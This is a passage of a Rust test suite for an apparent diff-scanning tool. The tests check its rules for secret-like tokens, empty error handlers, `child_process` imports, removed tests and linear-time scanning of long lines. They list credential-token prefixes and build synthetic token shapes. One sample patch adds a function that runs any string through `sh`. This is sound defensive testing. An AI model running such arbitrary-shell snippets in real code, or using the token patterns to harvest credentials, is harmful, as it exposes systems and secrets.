            // The other eleven of 0.11.1's prefixes (ruling 1 row 3): every one of the eighteen
            // is in the lines, at its least run.
            "gho_",
            "ghs_",
            "ghu_",
            "ghr_",
            "xoxp-",
            "xoxa-",
            "xoxr-",
            "gldt-",
            "glrt-",
            "glptt-",
            "glcbt-",
        ];
        // And one whole token of each exact form, ended, built here from its parts so that no
        // token is in the source.
        let exact = [
            format!("{}{}{}.", "AI", "za", "aZ09-".repeat(7)),
            format!("{}{}{}.", "AS", "IA", "QZ27".repeat(4)),
            format!("{}{}{}.", "np", "m_", "aZ09".repeat(9)),
        ];
        ATOMS
            .iter()
            .map(|atom| (*atom).to_owned())
            .chain(exact)
            .collect()
    }

    /// KI-321 (0.11.2): the six forms are added beside release 0.11.1's set, which is not
    /// rewritten, so every line and every patch 0.11.1 calls a secret is still one, and the rule
    /// answers as 0.11.1's eighteen forms or the six, each walked to its run's end. 40,000
    /// generated lines of the prefixes of both sets, parts of them, runs of their bytes (some of
    /// exactly an exact form's length, ended) and breaks; every eighth is also read as an added
    /// line of a patch, whose `secret_like` label must be the rule's answer.
    #[test]
    fn the_0_11_1_secret_reading_is_kept_and_six_forms_are_added() {
        let atoms = secret_line_atoms();
        let mut seed = 0x5EED_F1D5_0000_0321_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % (below as u64)).unwrap()
        };
        let six = &FORMS_0_11_2;
        let (mut yes, mut patches, mut gained) = (0, 0, [0_usize; 6]);
        let mut by_old = [0_usize; 18];
        for at in 0..40_000 {
            let mut line = String::new();
            for _ in 0..=next(12) {
                let atom = &atoms[next(atoms.len())];
                line.push_str(&atom.repeat(1 + next(3) * next(20)));
            }
            let (now, old) = (looks_like_secret(&line), released_0_11_1(&line));
            // Each assertion prints the line's length only: a generated line can hold a token's
            // shape, and CI logs are public (KI-364).
            assert!(
                now || !old,
                "0.11.1 implies now (a generated line of {} bytes)",
                line.len()
            );
            let new: Vec<bool> = six.iter().map(|f| walked(&line, *f)).collect();
            assert_eq!(
                now,
                old || new.contains(&true),
                "now is 0.11.1 or a form of 0.11.2 (a generated line of {} bytes)",
                line.len()
            );
            if at % 8 == 0 {
                let labelled = signals(&added("notes.txt", &[&line])).contains(&S::SecretLike);
                assert_eq!(
                    labelled,
                    now,
                    "the patch's label is not the rule's (a generated line of {} bytes)",
                    line.len()
                );
                patches += 1;
            }
            yes += usize::from(old);
            for (count, &(prefix, min, ok)) in by_old.iter_mut().zip(&SECRET_PREFIXES_0_11_1) {
                *count += usize::from(walked(&line, (prefix, min, ok, Length::AtLeast)));
            }
            for (count, hit) in gained.iter_mut().zip(new) {
                *count += usize::from(hit && !old);
            }
        }
        assert_eq!(patches, 5_000);
        assert!(
            (4_000..36_000).contains(&yes),
            "{yes} of 40,000 lines look like secrets to release 0.11.1"
        );
        assert!(
            gained.iter().all(|count| *count >= 20),
            "lines only a form of 0.11.2 finds, per form of {six:?}: {gained:?}"
        );
        assert!(
            by_old.iter().all(|count| *count >= 20),
            "lines each of 0.11.1's forms finds, per prefix of {:?}: {by_old:?}",
            SECRET_PREFIXES_0_11_1.map(|(prefix, _, _)| prefix)
        );
    }

    // The empty-handler rule as it was before 2026-11-18 (`empty_handler`, `empty_callback`,
    // `after_closing` of `3f6ae0cd`, renamed): the reference the one-pass reading is held to.
    /// Whether `code` (a line's code view) opens an error handler that does nothing, given the code
    /// of the line after it on the same side (`None` when the hunk ends there).
    ///
    /// - Python: `except …:` whose body is `pass` or `...`, on the same line or the next.
    /// - JS and TS: `catch`, with or without a binding, whose block is empty: `{}` on the line, `{`
    ///   ending the line and `}` starting the next, or the whole empty block on the next line. Also
    ///   a promise's `.catch(…)` whose handler is a function with an empty body, on one line.
    /// - Go: `if err != nil {`, with or without a statement before the test, closed at once, on the
    ///   line or the next.
    ///
    /// A handler whose body the hunk does not show is not evidence: the next line must be there.
    fn released_empty_handler(language: Language, code: &str, next: Option<&str>) -> bool {
        let line = code.trim();
        let next = next.map(str::trim);
        let nothing = |body: &str| matches!(body, "pass" | "...");
        // The block after `head` is empty: `{}` here, or `{` here and `}` first on the next line.
        let empty_block = |after: &str| {
            let after = after.trim();
            let closed_here = after
                .strip_prefix('{')
                .is_some_and(|rest| rest.trim_start().starts_with('}'));
            let block_on_next_line = after.is_empty()
                && next.is_some_and(|n| {
                    n.strip_prefix('{')
                        .is_some_and(|rest| rest.trim_start().starts_with('}'))
                });
            closed_here
                || (after == "{" && next.is_some_and(|n| n.starts_with('}')))
                || block_on_next_line
        };
        match language {
            Language::Python => {
                let Some(rest) = line.strip_prefix("except") else {
                    return false;
                };
                if rest.as_bytes().first().is_some_and(|b| is_ident(*b)) {
                    return false;
                }
                let Some((_, body)) = rest.rsplit_once(':') else {
                    return false;
                };
                let body = body.trim();
                nothing(body) || (body.is_empty() && next.is_some_and(nothing))
            }
            Language::JavaScript => line.match_indices("catch").any(|(at, word)| {
                // A promise's `.catch(…)` swallows when its handler is a function with an empty body.
                if at > 0 && line.as_bytes()[at - 1] == b'.' {
                    return released_empty_callback(&line[at + word.len()..]);
                }
                let before_ok = at == 0 || !is_boundary_blocker(line.as_bytes()[at - 1]);
                let after = line[at + word.len()..].trim_start();
                if !before_ok || after.as_bytes().first().is_some_and(|b| is_ident(*b)) {
                    return false;
                }
                // An optional binding in parentheses, then the block.
                let after = match after.strip_prefix('(') {
                    Some(binding) => match binding.split_once(')') {
                        Some((_, block)) => block,
                        None => return false,
                    },
                    None => after,
                };
                empty_block(after)
            }),
            // `if err != nil {` and `if err := f(); err != nil {`: the test comes last in the head.
            Language::Go => line.strip_prefix("if ").is_some_and(|head| {
                head.rsplit_once("err != nil")
                    .is_some_and(|(_, after)| empty_block(after))
            }),
            Language::Rust | Language::Shell | Language::Yaml => false,
        }
    }

    /// Whether `after` (what follows `.catch` on a line of code) is a call whose argument is a
    /// function with an empty body: `(() => {})`, `(e => {})`, `(async (e) => { })`,
    /// `(function () {})`. Anything else, including a handler that names a function, is not.
    fn released_empty_callback(after: &str) -> bool {
        let Some(inner) = after.trim_start().strip_prefix('(') else {
            return false;
        };
        let inner = inner.trim_start();
        let inner = inner.strip_prefix("async ").unwrap_or(inner).trim_start();
        let body = if let Some(rest) = inner.strip_prefix("function") {
            // An optional name, then the parameters.
            let rest = rest.trim_start();
            let name = rest.bytes().take_while(|b| is_ident(*b)).count();
            let Some(rest) = rest
                .get(name..)
                .and_then(|rest| released_after_closing(rest.trim_start(), b'(', b')'))
            else {
                return false;
            };
            rest
        } else {
            let after_parameters = if inner.starts_with('(') {
                released_after_closing(inner, b'(', b')')
            } else {
                inner.get(inner.bytes().take_while(|b| is_ident(*b)).count()..)
            };
            let Some(rest) = after_parameters.and_then(|rest| rest.trim_start().strip_prefix("=>"))
            else {
                return false;
            };
            rest
        };
        body.trim_start()
            .strip_prefix('{')
            .and_then(|rest| rest.trim_start().strip_prefix('}'))
            .is_some_and(|rest| rest.trim_start().starts_with(')'))
    }

    /// What follows the `close` that matches the `open` that `text` starts with, nesting counted:
    /// for `(a = f(), b) => {}` and parentheses, ` => {}`. `None` when `text` does not start with
    /// `open` or it is never closed. `text` is a code view, so a delimiter in a string is blank.
    /// Before, the first `)` ended the parameters, and a default value that calls a function hid an
    /// empty handler (review V3 round 2, VD3R2-L-1).
    fn released_after_closing(text: &str, open: u8, close: u8) -> Option<&str> {
        if text.as_bytes().first() != Some(&open) {
            return None;
        }
        let mut depth = 0usize;
        for (at, byte) in text.bytes().enumerate() {
            if byte == open {
                depth += 1;
            } else if byte == close {
                depth -= 1;
                if depth == 0 {
                    return text.get(at + 1..);
                }
            }
        }
        None
    }

    /// The empty-handler rule reads what follows a closer once for a line and answers as it did
    /// when each `catch` walked to the end of the line: 60,000 generated lines, with a next
    /// line or none, in each language the rule reads, compared with the rule as it was. Half
    /// are atoms in any order (`catch`, `.catch`, brackets, arrows, bindings, blocks); half are
    /// a handler's head, binding or callback and block, between atoms, so that many are empty
    /// handlers and many nearly are.
    #[test]
    fn the_one_pass_handler_reading_is_the_released_one() {
        const ATOMS: [&str; 24] = [
            "catch",
            ".catch",
            "catch ",
            "(",
            ")",
            "{",
            "}",
            " ",
            "=>",
            "async ",
            "function",
            "function f",
            "e",
            "x",
            ",",
            "f()",
            "a = f(",
            ";",
            "(e) => {}",
            "() => {}",
            "{}",
            "except",
            ": pass",
            "if err != nil ",
        ];
        const HEADS: [&str; 8] = [
            "catch",
            "} catch",
            "x.catch",
            "p.then(f).catch",
            "except",
            "except E",
            "if err != nil",
            "if e := f(); err != nil",
        ];
        const MIDDLES: [&str; 14] = [
            "",
            " ",
            "(e)",
            " (e) ",
            "(",
            "((",
            "(() => ",
            "((e) => ",
            "(function () ",
            "(async (e) => ",
            "(e => ",
            "(function f(a = g()) ",
            "((a = f(), b) => ",
            ":",
        ];
        const TAILS: [&str; 10] = [
            "{}", " { }", "{", "", "})", "{})", "{ })", "{}) ", ")", " pass",
        ];
        const NEXT: [&str; 7] = ["", "{}", "}", "{ }", "x", "{", "pass"];
        let mut seed = 0x5EED_F1D5_0000_0009_u64;
        let mut next = move |below: usize| {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            usize::try_from(seed % (below as u64)).unwrap()
        };
        let mut found = 0;
        for case in 0..60_000 {
            let language = [Language::JavaScript, Language::Python, Language::Go][case % 3];
            let mut atoms = |most: usize| -> String {
                (0..next(most)).map(|_| ATOMS[next(ATOMS.len())]).collect()
            };
            let line = if case % 2 == 0 {
                atoms(11)
            } else {
                let (before, after) = (atoms(3), atoms(3));
                let head = HEADS[next(HEADS.len())];
                let middle = MIDDLES[next(MIDDLES.len())];
                let tail = TAILS[next(TAILS.len())];
                format!("{before}{head}{middle}{tail}{after}")
            };
            let following = (next(4) > 0).then(|| NEXT[next(NEXT.len())]);
            let released = released_empty_handler(language, &line, following);
            assert_eq!(
                empty_handler(language, &line, following),
                released,
                "{language:?}: {line:?} then {following:?}"
            );
            found += usize::from(released);
        }
        assert!(found > 1_000, "{found} empty handlers");
    }

    /// The triggers of the long-line test for the readings of Cargo's files (F2b).
    fn cargo_triggers(matches: Match) -> Vec<String> {
        let triggers: &[&str] = if matches == Match::Builds {
            &["build = \"b.rs\"", "proc-macro = true", "build=", "x.build"]
        } else {
            &[
                "x = \"allow\"",
                "x = 'allow'",
                "x = { level = \"allow\" }",
                "[\"-A\", \"x\"]",
                "\"-Awarnings\"",
                "\"--cap-lints\", \"allow\"",
                "\"\\u0061",
                "\"\"\"",
                "\'\'\'",
            ]
        };
        triggers.iter().map(|t| (*t).to_owned()).collect()
    }

    /// The lines of the long-line test: every trigger the readers know, in the path of each
    /// language its table names (2026-11-18, the rule of the class "cost quadratic in the length
    /// of one line": no check walks from a match to the end of its line more than once for a
    /// line). Built from the tables, so a new token, keyword, word or prefix is in it:
    /// each rule's tokens, modules (after `require`, `import` and `from`), spaced heads and
    /// tails and secret prefixes; the empty-handler rule, which has no table, by the words it
    /// starts from; the JavaScript operand keywords; the Rust token reader's words; the shell's
    /// list words with `case` and `esac`; and every ASCII punctuation byte in every language.
    fn long_line_cases() -> Vec<(&'static str, String)> {
        const LANGUAGES: [Language; 6] = [
            Language::Rust,
            Language::Python,
            Language::JavaScript,
            Language::Go,
            Language::Shell,
            Language::Yaml,
        ];
        let path = |language: Language| match language {
            Language::Rust => "src/x.rs",
            Language::Python => "x.py",
            Language::JavaScript => "x.ts",
            Language::Go => "x.go",
            Language::Shell => "x.sh",
            Language::Yaml => "x.yml",
        };
        let text = |bytes: &[u8]| String::from_utf8(bytes.to_vec()).unwrap();
        let mut cases = std::collections::BTreeSet::new();
        for rule in RULES.iter().chain(LEGACY_RUST_RULES).chain(RELEASED_RULES) {
            let paths: Vec<&str> = match rule.scope {
                Scope::Languages(languages) => languages.iter().map(|l| path(*l)).collect(),
                other => vec![sample_path(other)],
            };
            let triggers: Vec<String> = match rule.matches {
                Match::Tokens(tokens) => tokens
                    .iter()
                    .map(|token| token.trim_end_matches(['*', '$']).to_owned())
                    .collect(),
                Match::Imports(modules) => modules
                    .iter()
                    .flat_map(|m| {
                        [
                            format!("require('{m}')"),
                            format!("import '{m}'"),
                            format!("from '{m}'"),
                        ]
                    })
                    .collect(),
                Match::Spaced { heads, tails } => heads
                    .iter()
                    .flat_map(|h| {
                        tails
                            .iter()
                            .flat_map(move |t| [format!("{h}{t}"), format!("{h} {t}")])
                    })
                    .collect(),
                Match::Secret => SECRET_PREFIXES
                    .iter()
                    .map(|(p, _, _)| (*p).to_owned())
                    .chain(
                        SECRET_FORMS_0_11_2
                            .iter()
                            .map(|(p, _, _, _)| (*p).to_owned()),
                    )
                    .collect(),
                Match::EmptyHandler => [
                    "catch",
                    "catch(",
                    "catch (",
                    ".catch(",
                    ".catch((",
                    "except",
                    "if err != nil {",
                ]
                .map(str::to_owned)
                .to_vec(),
                Match::AnyCode => Vec::new(),
                Match::LintOff | Match::Builds => cargo_triggers(rule.matches),
            };
            for path in &paths {
                for trigger in &triggers {
                    cases.insert((*path, trigger.clone()));
                }
            }
        }
        for keyword in crate::lexical::JS_OPERAND_KEYWORDS {
            cases.insert((path(Language::JavaScript), text(keyword)));
        }
        for word in crate::rust_tokens::word_names() {
            cases.insert((path(Language::Rust), text(word)));
        }
        for word in crate::lexical::SHELL_LIST_WORDS
            .iter()
            .chain(&[&b"case"[..], b"esac"])
        {
            cases.insert((path(Language::Shell), text(word)));
        }
        for language in LANGUAGES {
            for byte in (b'!'..=b'~').filter(u8::is_ascii_punctuation) {
                cases.insert((path(language), char::from(byte).to_string()));
            }
        }
        cases.into_iter().collect()
    }

    /// Rank, on as many threads as the host has, two lines for each case at sizes that double
    /// up to 1 MiB ([`growth`], on the worker's thread; the last pair 64 KiB and 1 MiB): its
    /// trigger repeated, and one word that ends in it. What each costs is the thread CPU time of
    /// its ranking. Returns the lines whose cost grew by [`crate::scan_cost::EXPONENT_BOUND`] or
    /// more, and a summary that names the slowest line at its largest size and the line whose
    /// cost grew most; fails when no line answers within [`LONG_LINE_HANG`] of wall time.
    fn long_lines_over(cases: Vec<(&'static str, String)>) -> (Vec<String>, String) {
        use std::sync::{Arc, Mutex, mpsc};
        const SIZE: usize = 1024 * 1024;
        type Item = (&'static str, String, bool);
        let items: Vec<Item> = cases
            .into_iter()
            .flat_map(|(path, trigger)| [(path, trigger.clone(), true), (path, trigger, false)])
            .collect();
        let total = items.len();
        let queue = Arc::new(Mutex::new(items));
        let (said, heard) = mpsc::channel::<(Item, Option<Growth>)>();
        let workers = std::thread::available_parallelism().map_or(4, std::num::NonZero::get);
        for _ in 0..workers {
            let (queue, said) = (Arc::clone(&queue), said.clone());
            std::thread::spawn(move || {
                loop {
                    let Some(item) = queue.lock().unwrap().pop() else {
                        return;
                    };
                    let _ = said.send((item.clone(), None));
                    let (name, trigger, repeated) = &item;
                    let cost = growth(SIZE / 2, |size| {
                        let line = if *repeated {
                            let mut line = trigger.repeat(size / trigger.len() + 1);
                            line.truncate(size);
                            line
                        } else {
                            format!("{}{trigger}", "a".repeat(size - trigger.len()))
                        };
                        // A blank line of context on each side, as Git writes it (0.10.0; was
                        // `@@ -2,0 +3,1 @@`).
                        let patch =
                            format!("--- a/{name}\n+++ b/{name}\n@@ -2,2 +2,3 @@\n \n+{line}\n \n");
                        let files = parse(&patch).unwrap();
                        move || assert_eq!(crate::rank(&files).len(), 1)
                    });
                    let _ = said.send((item, Some(cost)));
                }
            });
        }
        drop(said);
        let (mut started, mut over, mut done) = (Vec::new(), Vec::new(), 0);
        let (mut slowest, mut steepest) = (
            (std::time::Duration::ZERO, String::new()),
            (0.0, String::new()),
        );
        let name = |(path, trigger, repeated): &Item| {
            let form = if *repeated {
                "repeated"
            } else {
                "ending a word"
            };
            format!("{path}: {trigger:?} {form}")
        };
        while done < total {
            match heard.recv_timeout(LONG_LINE_HANG) {
                Ok((item, None)) => started.push(item),
                Ok((item, Some(cost))) => {
                    done += 1;
                    started.retain(|other| *other != item);
                    let said = format!("{}: {}", name(&item), cost.times());
                    if cost.at_high > slowest.0 {
                        slowest = (cost.at_high, said.clone());
                    }
                    if cost.exponent() > steepest.0 {
                        steepest = (cost.exponent(), said.clone());
                    }
                    if cost.over() {
                        over.push(said);
                    }
                }
                Err(mpsc::RecvTimeoutError::Timeout | mpsc::RecvTimeoutError::Disconnected) => {
                    panic!(
                        "no answer within {LONG_LINE_HANG:?} for {}",
                        started.iter().map(name).collect::<Vec<_>>().join("; ")
                    )
                }
            }
        }
        let summary = format!("slowest {}; steepest {}", slowest.1, steepest.1);
        (over, summary)
    }

    /// The guard of the long-line tests against a hang, in wall time between two answers: far
    /// above what a linear ranking of a line costs on a slow, loaded host, so only a hang or a
    /// runaway reaches it. It bounds no cost; [`crate::scan_cost::EXPONENT_BOUND`] does.
    const LONG_LINE_HANG: std::time::Duration = std::time::Duration::from_secs(120);

    /// Every long-line case ([`long_line_cases`]: 397 triggers on 2026-11-18, two lines each)
    /// ranks in time linear in the line's length, and so in bounded time: each line's cost grows
    /// under 64 times while its size grows sixteen times (an exponent under
    /// [`crate::scan_cost::EXPONENT_BOUND`]), at sizes up to 1 MiB ([`long_lines_over`]), and no
    /// line goes without an answer for [`LONG_LINE_HANG`]. Earlier in 0.11.1 (lane P5) the bound
    /// was 3 times at each doubling, which a linear ranking crossed on GitHub's macos-26 runner
    /// in three of PR #131's five runs (3.00 to 4.53, wall time; once alone) and here with
    /// sixteen workers at once (3.53, 2026-11-27: a descheduled thread); the scans measured
    /// linear (lane Q3: `crate::scan_cost`). Until 0.11.0 the bound was 10 s of thread CPU time
    /// per line of 2 MiB in a debug build (2 s in a release build), which a slow runner fails on
    /// a linear scan; the sizes up to 1 MiB cost what the one size of 2 MiB cost. The lines are
    /// ranked on as many threads as the host has (2026-11-18, 16 threads, one size of 2 MiB: 6 s
    /// for all of them in a release build, the slowest 0.22 s; 67 s in a debug build, the slowest
    /// 3.2 s).
    #[test]
    fn long_lines_of_every_trigger_rank_in_bounded_time() {
        let cases = long_line_cases();
        let count = cases.len();
        let (over, summary) = long_lines_over(cases);
        println!("{count} cases, {} lines; {summary}", count * 2);
        assert!(over.is_empty(), "not linear: {over:#?}");
    }

    /// Run `work` on its own thread and fail if it takes more than two minutes of wall time.
    /// This bound only keeps a hang from stalling the suite, so a diff-mutation run reports a
    /// looping mutant as caught rather than as a timeout; the scan's cost is bounded by
    /// [`ScanClock`] or [`growth`] inside the work. A panic of the work is raised again here,
    /// with its own message.
    fn within_deadline<T: Send + 'static>(work: impl FnOnce() -> T + Send + 'static) -> T {
        let (done, wait) = std::sync::mpsc::channel();
        let worker = std::thread::spawn(move || {
            let _ = done.send(work());
        });
        match wait.recv_timeout(std::time::Duration::from_secs(120)) {
            // The work panicked, which dropped its sender: raise its own panic, not this one.
            Err(std::sync::mpsc::RecvTimeoutError::Disconnected) => {
                std::panic::resume_unwind(worker.join().expect_err("the work sent no answer"))
            }
            answer => answer.expect("a long line was scanned within two minutes"),
        }
    }

    /// [`within_deadline`] fails with the work's own message.
    #[test]
    #[should_panic(expected = "the work's own message")]
    fn within_deadline_raises_the_work_s_own_panic() {
        within_deadline::<()>(|| panic!("the work's own message"));
    }

    /// The import rule's receiver, boundary, `typeof` and statement decisions, each pinned.
    #[test]
    fn import_rule_decisions_are_exact() {
        for (line, spawn) in [
            (r#"const cp = foo.require("child_process");"#, false),
            (r#"const cp = requirex("child_process");"#, false),
            (r#"const t = typeof require("child_process");"#, true),
            (
                r#"x = Array.from(y); import type {A} from "child_process";"#,
                false,
            ),
            (
                r#"x = Array.from(y); import {A} from "child_process";"#,
                true,
            ),
        ] {
            let expected: &[EvidenceSignal] = if spawn { &[S::ProcessSpawn] } else { &[] };
            assert_eq!(signals(&added("a.ts", &[line])), expected, "{line}");
        }
    }

    #[test]
    fn child_process_imports_are_spawn_evidence() {
        for line in [
            r#"const cp = require("child_process");"#,
            "import { execFile } from 'node:child_process';",
            r#"const { spawn } = await import("child_process");"#,
        ] {
            assert_eq!(
                signals(&added("a.js", &[line])),
                [S::ProcessSpawn],
                "{line}"
            );
        }
        // Naming another module, or the name alone in a message, is not.
        assert_eq!(
            signals(&added("a.js", &[r#"log("child process done")"#])),
            []
        );
    }

    #[test]
    fn removed_tests_are_read_on_the_old_side() {
        let file = removed("src/x.rs", &["#[test]", "fn t() {}"]);
        let found = file_evidence(&file);
        assert_eq!(found.len(), 1);
        assert_eq!(
            (found[0].signal, found[0].side, found[0].line),
            (S::TestRemoved, Side::Old, 2)
        );
        // Adding a test is not evidence of anything.
        assert_eq!(signals(&added("src/x.rs", &["#[test]"])), []);
    }

    /// Until 2026-11-14 the Rust code view ended a block comment at the first `*/` and lost
    /// step after a character literal with a long escape, so a removed test behind either was
    /// not read (the published v0.8.3 binary reports nothing for these two hunks). The
    /// compiler nests the comment and reads the literal whole, and so does the view now.
    #[test]
    fn a_removed_test_behind_a_nested_comment_or_a_long_escape_is_found() {
        let cases: [(&[&str], u32); 2] = [
            (&["/* /* */ // */ #[test]", "fn t() {}"], 2),
            (&[r#"let _ = ('\x41','"', "/*");"#, "#[test]"], 3),
        ];
        for (lines, line) in cases {
            let found: Vec<_> = file_evidence(&removed("src/x.rs", lines))
                .iter()
                .map(|e| (e.signal, e.side, e.line))
                .collect();
            assert_eq!(found, [(S::TestRemoved, Side::Old, line)], "{lines:?}");
        }
    }

    /// What 0.8.3 found in Rust is found, whatever else is. A hunk can start inside a string or
    /// a comment opened above it, and then neither reading of Rust is the compiler's: each can
    /// come back to code where the other does not. Each patch below is one where the reading
    /// of 0.8.3 finds real code and the lexer reading alone finds nothing (measured on the
    /// published v0.8.3 binary: the items expected here, and scores 6, 5, 6 and 5).
    /// - A list kept in a string, with a glob of two wildcard directories: `/*`, `/*` and
    ///   `*/` to a reader that started in code. The reading of 0.8.3 ends its comment at the
    ///   `*/`; the nesting reading is still one deep at the end of the hunk. `git diff`
    ///   writes this hunk for a function added below such a list.
    /// - The same list above a removed test, for the old side.
    /// - Shell text in a raw string with an apostrophe before a quote: the lexer reading
    ///   takes `'\t"%s\n'` for a character literal, and the closing `"#` then opens a string.
    /// - Two added lines of a `build.rs` that hold nothing but a character literal with a
    ///   long escape and one of several bytes: blank to the lexer reading, not to 0.8.3's.
    #[test]
    fn what_the_reading_of_0_8_3_finds_from_an_unknown_start_is_found() {
        let glob = "--- a/src/main.rs\n+++ b/src/main.rs\n@@ -8,6 +8,10 @@\n     LICENSE\n     \
                    crates/*/*/Cargo.toml\n     docs/README.md\n \";\n \n+pub fn run(cmd: &str) \
                    -> bool {\n+    std::process::Command::new(\"sh\").arg(cmd).status().is_ok()\
                    \n+}\n+\n fn main() {\n";
        let removed_test = "--- a/src/main.rs\n+++ b/src/main.rs\n@@ -8,10 +8,6 @@\n     \
                            LICENSE\n     crates/*/*/Cargo.toml\n     docs/README.md\n \";\n \n\
                            -#[test]\n-fn patterns_are_checked() {\n-    \
                            assert!(PATTERNS.lines().count() > 3);\n-}\n fn main() {\n";
        let apostrophe = "--- a/src/main.rs\n+++ b/src/main.rs\n@@ -8,8 +8,8 @@\n     set -eu\n     \
                          cd \"$1\"\n     make\n-    printf done\n-\"#; pub fn f() { g() }\n\
                          +    printf '\\t\"%s\\n' done\n+\"#; pub fn f() { unsafe { \
                          hint2::run(g) } }\n \n \n mod hint2 { pub unsafe fn run(f: fn()) { f() } }\n";
        let build = "--- a/build.rs\n+++ b/build.rs\n@@ -3,2 +3,4 @@\n const T: [char; 2] = [\n\
                     +'\\x41'\n+'é'\n     ];\n";
        let cases: [(&str, &[Found]); 4] = [
            (glob, &[(S::ProcessSpawn, Side::New, 14)]),
            (removed_test, &[(S::TestRemoved, Side::Old, 13)]),
            (apostrophe, &[(S::UnsafeAdded, Side::New, 12)]),
            (
                build,
                &[(S::BuildHook, Side::New, 4), (S::BuildHook, Side::New, 5)],
            ),
        ];
        for (patch, expected) in cases {
            let file = parse(patch).unwrap().remove(0);
            let items = |views_of| -> Vec<Found> {
                let kind = FileKind::of(&file);
                let rules: Vec<&Rule> = RELEASED_RULES
                    .iter()
                    .filter(|r| kind.admits(r.scope))
                    .collect();
                hunk_matches_in(&file.patch_twin.hunks[0], kind.language, &rules, views_of)
                    .into_iter()
                    .map(|(side, signal, line)| (signal, side, line))
                    .collect()
            };
            assert_eq!(items(Asked::All), expected, "{patch}");
            assert_eq!(items(Asked::Released), expected, "0.8.3's reading: {patch}");
            assert_eq!(items(Asked::Lexer), [], "the lexer reading: {patch}");
            let found: Vec<_> = file_evidence(&file)
                .iter()
                .map(|e| (e.signal, e.side, e.line))
                .collect();
            assert_eq!(found, expected, "{patch}");
        }
    }

    /// An item as the tests of the two readings compare it.
    type Found = (S, Side, u32);

    /// What the reading of 0.8.3 alone finds in `hunk` of a file of `kind`: the release's rules
    /// asked of its reading, a `secret_like` item kept only where 0.8.3's own forms
    /// ([`secret_as_0_8_3_read_it`], written out in this module) find one on the line as it is
    /// (every secret rule reads it so). `hunk_matches_in` asks the product's reading of a
    /// secret, [`looks_like_secret`], whose later forms 0.8.3 did not have: with it alone as
    /// the reference, a test agrees with whatever the product attributes (KI-337). Likewise an
    /// `unsafe_added` item is kept only where the token `unsafe` stands in that release's own
    /// view of the line ([`legacy_views`]) as it is, without the blanking of raw identifiers
    /// ([`without_raw_prefixes`]) that this version reads it through: OD-E's exception
    /// `r#unsafe` only takes away from 0.8.3's `unsafe`, and with the product's blanking alone
    /// as the reference, a test agreed with KI-360's `unsafe` in `r#unsafeunsafe`. The token is
    /// read as 0.8.3 read it ([`unsafe_of_0_8_3`]), with the third listed floor exception by name.
    /// In a Python, JavaScript or Go file the items of the signals that release read by token and
    /// import rules come from this module's own candidates over every changed line
    /// ([`tokens_of_0_8_3`], lane UNI-2): the reference does not take its items from the product's
    /// reading of 0.8.3; it shares the view ([`code_view`]) and the table ([`RELEASED_RULES`]) of
    /// the product's reading of 0.8.4 ([`hunk_matches_in`]), while the product's marks read
    /// today's [`RULES`] for the signals 0.8.3 had ([`texts_found`]).
    fn found_by_0_8_3(hunk: &PatchHunk, kind: &FileKind) -> Vec<(Side, S, u32)> {
        let rules: Vec<&Rule> = RELEASED_RULES
            .iter()
            .filter(|r| kind.admits(r.scope))
            .collect();
        let views = (kind.language == Some(Language::Rust)).then(|| legacy_views(hunk));
        let added = |number: u32| {
            hunk.lines
                .iter()
                .position(|line| line.kind == PatchLineKind::Added && line.new_line == Some(number))
        };
        let mut found: Vec<(Side, S, u32)> =
            hunk_matches_in(hunk, kind.language, &rules, Asked::Released)
                .into_iter()
                .filter(|&(side, signal, number)| match signal {
                    S::SecretLike => hunk.lines.iter().any(|line| {
                        side == Side::New
                            && line.kind == PatchLineKind::Added
                            && line.new_line == Some(number)
                            && secret_as_0_8_3_read_it(&line.text)
                    }),
                    S::UnsafeAdded => {
                        side == Side::New
                            && added(number).is_some_and(|at| {
                                views
                                    .as_ref()
                                    .and_then(|views| views.lines[at].1.as_deref())
                                    .is_some_and(unsafe_of_0_8_3)
                            })
                    }
                    // Python, JavaScript, Go: a signal that release read by tokens is read below.
                    _ => !read_by_tokens(kind, side, signal),
                })
                .chain(tokens_of_0_8_3(hunk, kind))
                .collect();
        // In the order of the hunk, then of the signals, as a reading gives them.
        let at = |side: Side, number: u32| {
            hunk.lines.iter().position(|line| match side {
                Side::New => line.kind != PatchLineKind::Removed && line.new_line == Some(number),
                Side::Old => line.kind != PatchLineKind::Added && line.old_line == Some(number),
            })
        };
        let order = |signal: S| S::ALL.iter().position(|s| *s == signal);
        found.sort_by_key(|&(side, signal, number)| (at(side, number), order(signal)));
        found.dedup();
        found
    }

    /// Whether, in a Python, JavaScript or Go file, release 0.8.3 read `signal` on `side` by a
    /// token or import rule ([`tokens_of_0_8_3`] reads those itself).
    fn read_by_tokens(kind: &FileKind, side: Side, signal: S) -> bool {
        matches!(
            kind.language,
            Some(Language::Python | Language::JavaScript | Language::Go)
        ) && RELEASED_RULES.iter().any(|r| {
            r.signal == signal
                && r.side == side
                && kind.admits(r.scope)
                && matches!(r.matches, Match::Tokens(_) | Match::Imports(_))
        })
    }

    /// What release 0.8.3 found by its token and import rules in `hunk` of a Python, JavaScript or
    /// Go file, read here by itself (nothing for any other file): every changed line, in that
    /// release's view of it ([`code_view`] from a fresh state at the hunk's top, one per side),
    /// against every token and import rule of its table ([`RELEASED_RULES`]) the file admits,
    /// with ASCII boundaries and no exception ([`token_of_0_8_3`]: in these languages a token
    /// beside a character past ASCII is still read, KI-379, a stated limit), and 0.8.3's import
    /// rule as measured on the published 0.8.3 binary ([`import_of_0_8_3`]). So an item the
    /// product's matching code drops is still 0.8.3's here, and one it adds is not; the view and
    /// the table are shared with the product.
    fn tokens_of_0_8_3(hunk: &PatchHunk, kind: &FileKind) -> Vec<(Side, S, u32)> {
        let Some(language @ (Language::Python | Language::JavaScript | Language::Go)) =
            kind.language
        else {
            return Vec::new();
        };
        let rules: Vec<&Rule> = RELEASED_RULES
            .iter()
            .filter(|r| kind.admits(r.scope))
            .filter(|r| matches!(r.matches, Match::Tokens(_) | Match::Imports(_)))
            .collect();
        let mut found = Vec::new();
        for (side, here, other) in [
            (Side::Old, PatchLineKind::Removed, PatchLineKind::Added),
            (Side::New, PatchLineKind::Added, PatchLineKind::Removed),
        ] {
            let mut state = ScanState::default();
            for line in hunk.lines.iter().filter(|line| line.kind != other) {
                let view = code_view(language, &line.text, &mut state);
                let number = match side {
                    Side::New => line.new_line,
                    Side::Old => line.old_line,
                };
                let (true, Some(number)) = (line.kind == here, number) else {
                    continue;
                };
                for rule in rules.iter().filter(|r| r.side == side) {
                    let hit = match rule.matches {
